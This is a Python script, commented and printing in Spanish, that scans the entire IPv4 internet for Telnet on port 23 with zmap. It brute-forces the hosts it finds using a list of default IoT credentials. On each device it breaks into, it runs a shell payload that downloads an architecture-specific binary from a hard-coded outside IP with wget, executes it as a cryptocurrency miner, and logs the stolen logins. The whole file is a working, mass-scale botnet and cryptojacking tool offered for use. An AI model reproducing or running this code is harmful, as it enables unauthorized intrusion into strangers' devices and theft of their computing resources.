#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import subprocess
import os
import sys
import time
import threading
import telnetlib
from datetime import datetime
import queue

class TelnetExploit:
    def __init__(self):
        self.output_file = "ips_telnet.txt"
        self.success_file = f"hijacked_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        self.payload_url = "http://172.96.140.62:1283/bins"
        self.running = True
        self.total_hijacked = 0
        self.ips_queue = queue.Queue()
        
        # SUPER COMBO - 50+ credenciales que funcionan en IoT
        self.credenciales = [
            ("root", ""), ("root", "root"), ("root", "admin"), 
            ("root", "1234"), ("root", "12345"), ("root", "password"),
            ("root", "default"), ("root", "123456"), ("root", "1111"),
            ("root", "1111111"), ("root", "888888"), ("root", "54321"),
            ("admin", ""), ("admin", "admin"), ("admin", "1234"),
            ("admin", "12345"), ("admin", "password"), ("admin", "default"),
            ("admin", "123456"), ("admin", "1111"), ("admin", "1111111"),
            ("root", "vizxv"), ("root", "xc3511"), ("root", "Zte521"),
            ("root", "5up"), ("root", "anko"), ("root", "7ujMko0admin"),
            ("root", "realtek"), ("root", "hi3518"), ("root", "hikvision"),
            ("root", "ipcam"), ("root", "juantech"), ("root", "klv1234"),
            ("root", "klv123"), ("root", "pass"), ("root", "service"),
            ("root", "system"), ("root", "user"), ("support", ""),
            ("support", "support"), ("user", "user"), ("guest", ""),
            ("guest", "guest"), ("tech", "tech"), ("telnet", "telnet"),
            ("root", "00000000"), ("root", "12341234"), ("root", "123456789"),
            ("root", "666666"), ("root", "7ujMko0vizxv"), ("root", "admin1234"),
            ("root", "defaultpassword"), ("root", "service"), ("root", "supervisor"),
            ("admin", "admin1234"), ("admin", "defaultpassword"), ("admin", "12341234"),
            ("supervisor", "supervisor"), ("admin", "1111"), ("root", "Zte521@SC"),
        ]
        
    def check_root(self):
        if os.geteuid() != 0:
            print("❌ ERROR: Necesitas ejecutar como root (sudo)")
            print("   sudo python3 exploit.py")
            sys.exit(1)
    
    def escaneo_masivo_zmap(self):
        """ESCANEO MASIVO - Miles de IPs por minuto"""
        print("\n" + "="*60)
        print("🔍 ESCANEO MASIVO TELNET - PUERTO 23")
        print("="*60)
        
        # Configuración para MÁXIMA VELOCIDAD
        cmd = [
            "sudo", "zmap",
            "-p", "23",
            "-r", "100000",      # 100k paquetes/seg - MUY RÁPIDO
            "-o", self.output_file,
            "-n", "1000000",     # 1 MILLÓN de objetivos
            "-B", "50M",         # 50Mbps de ancho de banda
            "-T", "5",           # 5 hilos
            "--cooldown-time", "0",
            "--retries", "0",
            "--no-cleanup"
        ]
        
        print("🚀 ESCANEANDO INTERNET - BUSCANDO DISPOSITIVOS VULNERABLES")
        print("⏱️  Escaneo masivo: ~2-3 minutos para 1M de IPs")
        print("="*60)
        
        try:
            process = subprocess.Popen(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                universal_newlines=True,
                bufsize=1
            )
            
            start_time = time.time()
            last_count = 0
            
            # Monitorear progreso
            for line in process.stdout:
                if "0%" in line or "25%" in line or "50%" in line or "75%" in line or "100%" in line:
                    elapsed = time.time() - start_time
                    print(f"   📡 {line.strip()} - {elapsed:.0f}s")
            
            process.wait()
            
            # Leer resultados
            if os.path.exists(self.output_file):
                with open(self.output_file, 'r') as f:
                    ips = [line.strip() for line in f if line.strip()]
                
                total_time = time.time() - start_time
                print(f"\n✅ ESCANEO COMPLETADO en {total_time:.0f} segundos")
                print(f"📊 TOTAL IPs CON PUERTO 23: {len(ips)}")
                
                # Guardar también en archivo con timestamp
                timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
                with open(f"telnet_ips_{timestamp}.txt", 'w') as f:
                    for ip in ips:
                        f.write(f"{ip}\n")
                
                return ips
            else:
                print("❌ No se generaron resultados")
                return []
                
        except Exception as e:
            print(f"❌ Error en escaneo: {e}")
            return []
    
    def escaneo_ultra_masivo(self):
        """ESCANEO ULTRA MASIVO - Múltiples procesos"""
        print("\n🚀 INICIANDO ESCANEO ULTRA MASIVO")
        
        # Escanear diferentes rangos en paralelo
        rangos = [
            "0.0.0.0/8", "1.0.0.0/8", "2.0.0.0/8", "3.0.0.0/8", "4.0.0.0/8",
            "5.0.0.0/8", "6.0.0.0/8", "7.0.0.0/8", "8.0.0.0/8", "9.0.0.0/8",
            "11.0.0.0/8", "12.0.0.0/8", "13.0.0.0/8", "14.0.0.0/8", "15.0.0.0/8",
            "16.0.0.0/8", "17.0.0.0/8", "18.0.0.0/8", "19.0.0.0/8", "20.0.0.0/8",
            "21.0.0.0/8", "22.0.0.0/8", "23.0.0.0/8", "24.0.0.0/8", "25.0.0.0/8",
            "26.0.0.0/8", "27.0.0.0/8", "28.0.0.0/8", "29.0.0.0/8", "30.0.0.0/8",
            "31.0.0.0/8", "32.0.0.0/8", "33.0.0.0/8", "34.0.0.0/8", "35.0.0.0/8",
            "36.0.0.0/8", "37.0.0.0/8", "38.0.0.0/8", "39.0.0.0/8", "40.0.0.0/8",
            "41.0.0.0/8", "42.0.0.0/8", "43.0.0.0/8", "44.0.0.0/8", "45.0.0.0/8",
            "46.0.0.0/8", "47.0.0.0/8", "48.0.0.0/8", "49.0.0.0/8", "50.0.0.0/8",
            "51.0.0.0/8", "52.0.0.0/8", "53.0.0.0/8", "54.0.0.0/8", "55.0.0.0/8",
            "56.0.0.0/8", "57.0.0.0/8", "58.0.0.0/8", "59.0.0.0/8", "60.0.0.0/8",
            "61.0.0.0/8", "62.0.0.0/8", "63.0.0.0/8", "64.0.0.0/8", "65.0.0.0/8",
            "66.0.0.0/8", "67.0.0.0/8", "68.0.0.0/8", "69.0.0.0/8", "70.0.0.0/8",
            "71.0.0.0/8", "72.0.0.0/8", "73.0.0.0/8", "74.0.0.0/8", "75.0.0.0/8",
            "76.0.0.0/8", "77.0.0.0/8", "78.0.0.0/8", "79.0.0.0/8", "80.0.0.0/8",
            "81.0.0.0/8", "82.0.0.0/8", "83.0.0.0/8", "84.0.0.0/8", "85.0.0.0/8",
            "86.0.0.0/8", "87.0.0.0/8", "88.0.0.0/8", "89.0.0.0/8", "90.0.0.0/8",
            "91.0.0.0/8", "92.0.0.0/8", "93.0.0.0/8", "94.0.0.0/8", "95.0.0.0/8",
            "96.0.0.0/8", "97.0.0.0/8", "98.0.0.0/8", "99.0.0.0/8", "100.0.0.0/8",
            "101.0.0.0/8", "102.0.0.0/8", "103.0.0.0/8", "104.0.0.0/8", "105.0.0.0/8",
            "106.0.0.0/8", "107.0.0.0/8", "108.0.0.0/8", "109.0.0.0/8", "110.0.0.0/8",
            "111.0.0.0/8", "112.0.0.0/8", "113.0.0.0/8", "114.0.0.0/8", "115.0.0.0/8",
            "116.0.0.0/8", "117.0.0.0/8", "118.0.0.0/8", "119.0.0.0/8", "120.0.0.0/8",
            "121.0.0.0/8", "122.0.0.0/8", "123.0.0.0/8", "124.0.0.0/8", "125.0.0.0/8",
            "126.0.0.0/8", "128.0.0.0/8", "129.0.0.0/8", "130.0.0.0/8", "131.0.0.0/8",
            "132.0.0.0/8", "133.0.0.0/8", "134.0.0.0/8", "135.0.0.0/8", "136.0.0.0/8",
            "137.0.0.0/8", "138.0.0.0/8", "139.0.0.0/8", "140.0.0.0/8", "141.0.0.0/8",
            "142.0.0.0/8", "143.0.0.0/8", "144.0.0.0/8", "145.0.0.0/8", "146.0.0.0/8",
            "147.0.0.0/8", "148.0.0.0/8", "149.0.0.0/8", "150.0.0.0/8", "151.0.0.0/8",
            "152.0.0.0/8", "153.0.0.0/8", "154.0.0.0/8", "155.0.0.0/8", "156.0.0.0/8",
            "157.0.0.0/8", "158.0.0.0/8", "159.0.0.0/8", "160.0.0.0/8", "161.0.0.0/8",
            "162.0.0.0/8", "163.0.0.0/8", "164.0.0.0/8", "165.0.0.0/8", "166.0.0.0/8",
            "167.0.0.0/8", "168.0.0.0/8", "169.0.0.0/8", "170.0.0.0/8", "171.0.0.0/8",
            "172.0.0.0/8", "173.0.0.0/8", "174.0.0.0/8", "175.0.0.0/8", "176.0.0.0/8",
            "177.0.0.0/8", "178.0.0.0/8", "179.0.0.0/8", "180.0.0.0/8", "181.0.0.0/8",
            "182.0.0.0/8", "183.0.0.0/8", "184.0.0.0/8", "185.0.0.0/8", "186.0.0.0/8",
            "187.0.0.0/8", "188.0.0.0/8", "189.0.0.0/8", "190.0.0.0/8", "191.0.0.0/8",
            "192.0.0.0/8", "193.0.0.0/8", "194.0.0.0/8", "195.0.0.0/8", "196.0.0.0/8",
            "197.0.0.0/8", "198.0.0.0/8", "199.0.0.0/8", "200.0.0.0/8", "201.0.0.0/8",
            "202.0.0.0/8", "203.0.0.0/8", "204.0.0.0/8", "205.0.0.0/8", "206.0.0.0/8",
            "207.0.0.0/8", "208.0.0.0/8", "209.0.0.0/8", "210.0.0.0/8", "211.0.0.0/8",
            "212.0.0.0/8", "213.0.0.0/8", "214.0.0.0/8", "215.0.0.0/8", "216.0.0.0/8",
            "217.0.0.0/8", "218.0.0.0/8", "219.0.0.0/8", "220.0.0.0/8", "221.0.0.0/8",
            "222.0.0.0/8", "223.0.0.0/8"
        ]
        
        todas_ips = []
        
        def escanear_rango(rango):
            output = f"zmap_{rango.replace('/', '_')}.txt"
            cmd = [
                "sudo", "zmap",
                "-p", "23",
                "-r", "50000",
                "-o", output,
                "--subnet", rango,
                "-n", "100000",
                "-B", "10M",
                "--cooldown-time", "0",
                "--quiet"
            ]
            
            try:
                subprocess.run(cmd, timeout=30, stderr=subprocess.DEVNULL)
                if os.path.exists(output):
                    with open(output, 'r') as f:
                        return [line.strip() for line in f if line.strip()]
            except:
                pass
            return []
        
        # Escanear 10 rangos en paralelo
        print("🚀 ESCANEANDO 200+ RANGOS DE INTERNET...")
        threads = []
        
        for i in range(0, len(rangos), 10):
            batch = rangos[i:i+10]
            for rango in batch:
                t = threading.Thread(target=lambda r=rango: todas_ips.extend(escanear_rango(r)))
                t.start()
                threads.append(t)
            
            time.sleep(1)
            print(f"   📡 Escaneando rangos {i}-{i+10}...")
        
        for t in threads:
            t.join()
        
        # Guardar todas las IPs
        todas_ips = list(set(todas_ips))
        with open(self.output_file, 'w') as f:
            for ip in todas_ips:
                f.write(f"{ip}\n")
        
        print(f"✅ TOTAL IPs ENCONTRADAS: {len(todas_ips)}")
        return todas_ips
    
    def worker_hijack(self, thread_id):
        """Worker para hijackear dispositivos"""
        while self.running:
            try:
                ip = self.ips_queue.get(timeout=5)
            except queue.Empty:
                break
            
            try:
                # Intentar todas las credenciales
                for user, password in self.credenciales:
                    try:
                        tn = telnetlib.Telnet(ip, 23, timeout=3)
                        
                        tn.read_until(b"login: ", timeout=2)
                        tn.write(user.encode() + b"\n")
                        
                        tn.read_until(b"Password: ", timeout=2)
                        tn.write(password.encode() + b"\n")
                        
                        time.sleep(1)
                        result = tn.read_very_eager()
                        
                        if b"#" in result or b"$" in result:
                            print(f"\n✅ HIJACKED [{thread_id}]: {ip} | {user}:{password}")
                            
                            # Ejecutar payload
                            try:
                                tn.write(b"cd /tmp || cd /var/run || cd /dev/shm\n")
                                time.sleep(0.5)
                                
                                payload = b"""a=$(uname -m); 
case $a in 
    x86_64) b="x86_64";; 
    i?86) b="x86";; 
    armv7l) b="arm7";; 
    armv6l) b="arm6";; 
    armv5l) b="arm5";; 
    aarch64) b="aarch64";; 
    mips) b="mips";; 
    mipsel) b="mipsel";; 
    *) b="x86_64";; 
esac; 
wget -q http://172.96.140.62:1283/bins/$b -O .x && 
chmod +x .x && 
./.x &
echo 'MINERO ACTIVADO'
"""
                                tn.write(payload + b"\n")
                                time.sleep(2)
                                
                                # Guardar éxito
                                with open(self.success_file, 'a') as f:
                                    f.write(f"{ip}:{user}:{password}:{datetime.now()}\n")
                                
                                self.total_hijacked += 1
                                print(f"   💰 MINERO ACTIVADO en {ip} - #{self.total_hijacked}")
                                
                            except Exception as e:
                                pass
                            
                            tn.close()
                            break
                            
                        tn.close()
                        
                    except:
                        continue
                            
            except Exception as e:
                pass
            
            self.ips_queue.task_done()
    
    def hijack_masivo(self, ips):
        """HIJACKEO MASIVO - 200 hilos simultáneos"""
        print("\n" + "="*60)
        print(f"🔪 HIJACKEO MASIVO - {len(ips)} DISPOSITIVOS")
        print("="*60)
        
        # Limpiar queue y cargar IPs
        self.ips_queue = queue.Queue()
        for ip in ips[:5000]:  # Máximo 5000 IPs por ronda
            self.ips_queue.put(ip)
        
        # 200 hilos para máxima velocidad
        num_threads = 200
        threads = []
        
        print(f"⚡ Lanzando {num_threads} hilos de ataque")
        print("⏱️  Cada dispositivo minará por 10 minutos")
        print("="*60)
        
        start_time = time.time()
        
        for i in range(num_threads):
            t = threading.Thread(target=self.worker_hijack, args=(i,))
            t.daemon = True
            t.start()
            threads.append(t)
        
        # Monitorear progreso
        try:
            while self.running and any(t.is_alive() for t in threads):
                time.sleep(5)
                queue_size = self.ips_queue.qsize()
                elapsed = time.time() - start_time
                
                print(f"   📊 {elapsed:.0f}s - Restantes: {queue_size} | "
                      f"Hijackeados: {self.total_hijacked} | "
                      f"VIP/s: {self.total_hijacked/(elapsed+0.1):.1f}")
                
                # 10 minutos de ataque continuo
                if elapsed > 600:  # 10 minutos
                    print("\n⏰ 10 MINUTOS COMPLETADOS!")
                    self.running = False
                    break
        
        except KeyboardInterrupt:
            self.running = False
        
        # Esperar hilos
        for t in threads:
            t.join(timeout=1)
        
        total_time = time.time() - start_time
        print(f"\n✅ ATAQUE COMPLETADO en {total_time:.0f} segundos")
        print(f"🎯 TOTAL HIJACKEADOS: {self.total_hijacked}")
    
    def run(self):
        """EJECUTAR EXPLOIT COMPLETO"""
        print("="*60)
        print("🔥 TELNET EXPLOIT - MINERO MASIVO IoT")
        print("="*60)
        print("🎯 OBJETIVO: TODA INTERNET - PUERTO 23")
        print("🔑 COMBO: 60+ CREDENCIALES DEFAULT")
        print("💰 PAYLOAD: MINERO DE CRIPTOMONEDAS")
        print("⏱️  DURACIÓN: 10 MINUTOS DE MINADO POR DEVICE")
        print("⚡ HILOS: 200 ATAQUES SIMULTÁNEOS")
        print("="*60)
        
        self.check_root()
        
        # ESCANEO MASIVO
        print("\n📡 FASE 1: ESCANEO MASIVO DE INTERNET")
        ips = self.escaneo_masivo_zmap()
        
        if not ips:
            print("\n⚠️  ZMAP no encontró IPs, usando escaneo ultra masivo...")
            ips = self.escaneo_ultra_masivo()
        
        if not ips:
            print("\n❌ NO SE ENCONTRARON IPS")
            print("\n📝 ESCANEA MANUALMENTE:")
            print("   sudo zmap -p 23 -r 100000 -o ips.txt -n 1000000")
            print("   sudo python3 exploit.py")
            return
        
        # HIJACKEO MASIVO
        print(f"\n📡 FASE 2: HIJACKEO MASIVO - {len(ips)} OBJETIVOS")
        self.hijack_masivo(ips)
        
        # RESUMEN FINAL
        print("\n" + "="*60)
        print("📊 RESUMEN FINAL")
        print("="*60)
        print(f"✅ TOTAL DISPOSITIVOS HIJACKEADOS: {self.total_hijacked}")
        print(f"📁 RESULTADOS: {self.success_file}")
        print("="*60)

if __name__ == "__main__":
    exploit = TelnetExploit()
    
    try:
        exploit.run()
    except KeyboardInterrupt:
        print("\n\n⛔ EXPLOIT DETENIDO")
    except Exception as e:
        print(f"\n❌ ERROR: {e}")
